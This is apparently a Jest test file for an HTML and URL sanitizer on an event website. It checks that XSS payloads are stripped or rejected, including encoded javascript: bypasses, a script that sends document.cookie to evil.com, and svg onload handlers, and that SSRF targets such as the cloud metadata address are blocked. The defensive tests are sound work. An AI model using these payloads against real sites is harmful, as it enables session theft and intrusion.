const {
  escapeHtml,
  sanitizeSafeUrl,
  sanitizeRichHtml,
  isSafeExternalHttpUrl,
} = require('./htmlSanitizer');

describe('htmlSanitizer', () => {
  describe('escapeHtml', () => {
    test('escapes all HTML control characters', () => {
      expect(escapeHtml(`<script>alert("x" & 'y')</script>`)).toBe(
        '&lt;script&gt;alert(&quot;x&quot; &amp; &#39;y&#39;)&lt;/script&gt;'
      );
    });
  });

  describe('sanitizeSafeUrl', () => {
    test('allows https, http, mailto, tel, and root-relative URLs', () => {
      expect(sanitizeSafeUrl('https://eventhub.id.vn/events/1')).toBe('https://eventhub.id.vn/events/1');
      expect(sanitizeSafeUrl('/events/music')).toBe('/events/music');
      expect(sanitizeSafeUrl('mailto:support@eventhub.id.vn')).toBe('mailto:support@eventhub.id.vn');
    });

    test('rejects javascript:, data:, vbscript:, and protocol-relative URLs including entity-encoded bypasses', () => {
      expect(sanitizeSafeUrl('javascript:alert(1)')).toBe('');
      expect(sanitizeSafeUrl('&#106;avascript:alert(1)')).toBe('');
      expect(sanitizeSafeUrl('&#x6a;avascript:alert(1)')).toBe('');
      expect(sanitizeSafeUrl('jav\tascript:alert(1)')).toBe('');
      expect(sanitizeSafeUrl('data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')).toBe('');
      expect(sanitizeSafeUrl('//evil.example.com/payload.js')).toBe('');
    });
  });

  describe('sanitizeRichHtml', () => {
    test('preserves safe formatting tags and forces rel="noopener noreferrer" on links', () => {
      const html = '<p><strong>Chào mừng</strong> đến <a href="https://eventhub.id.vn">EventHub</a></p>';
      const clean = sanitizeRichHtml(html);
      expect(clean).toContain('<p><strong>Chào mừng</strong>');
      expect(clean).toContain('href="https://eventhub.id.vn"');
      expect(clean).toContain('rel="noopener noreferrer"');
    });

    test('strips script, iframe, svg, style, form tags with their inner payloads', () => {
      const payload =
        '<p>An toàn</p><script>fetch("https://evil.com?c="+document.cookie)</script>' +
        '<svg onload="alert(1)"><circle /></svg><iframe src="https://evil.com"></iframe>';
      const clean = sanitizeRichHtml(payload);
      expect(clean).toBe('<p>An toàn</p>');
    });

    test('neutralizes event handlers, dangerous inline CSS, and nested tag tricks', () => {
      const payload =
        '<p onclick="alert(1)" style="color: #ff0000; background-image: url(javascript:alert(1)); width: expression(alert(1))">Text</p>' +
        '<img src="https://res.cloudinary.com/demo/image/upload/sample.jpg" onerror="alert(1)" />' +
        '<scr<script>ipt>alert(1)</script>';
      const clean = sanitizeRichHtml(payload);
      expect(clean).not.toContain('onclick');
      expect(clean).not.toContain('onerror');
      expect(clean).not.toContain('javascript:');
      expect(clean).not.toContain('expression');
      expect(clean).not.toContain('<script');
      expect(clean).toContain('style="color: #ff0000"');
      expect(clean).toContain('src="https://res.cloudinary.com/demo/image/upload/sample.jpg"');
    });
  });

  describe('isSafeExternalHttpUrl', () => {
    test('blocks localhost, loopback, link-local metadata, and RFC1918 private IPs', () => {
      expect(isSafeExternalHttpUrl('http://localhost:5000/admin')).toBe(false);
      expect(isSafeExternalHttpUrl('http://127.0.0.1:6379')).toBe(false);
      expect(isSafeExternalHttpUrl('http://169.254.169.254/latest/meta-data')).toBe(false);
      expect(isSafeExternalHttpUrl('http://192.168.1.10/secret')).toBe(false);
      expect(isSafeExternalHttpUrl('http://10.0.0.5/internal')).toBe(false);
      expect(isSafeExternalHttpUrl('https://res.cloudinary.com/demo/raw/upload/doc.pdf')).toBe(true);
    });
  });
});

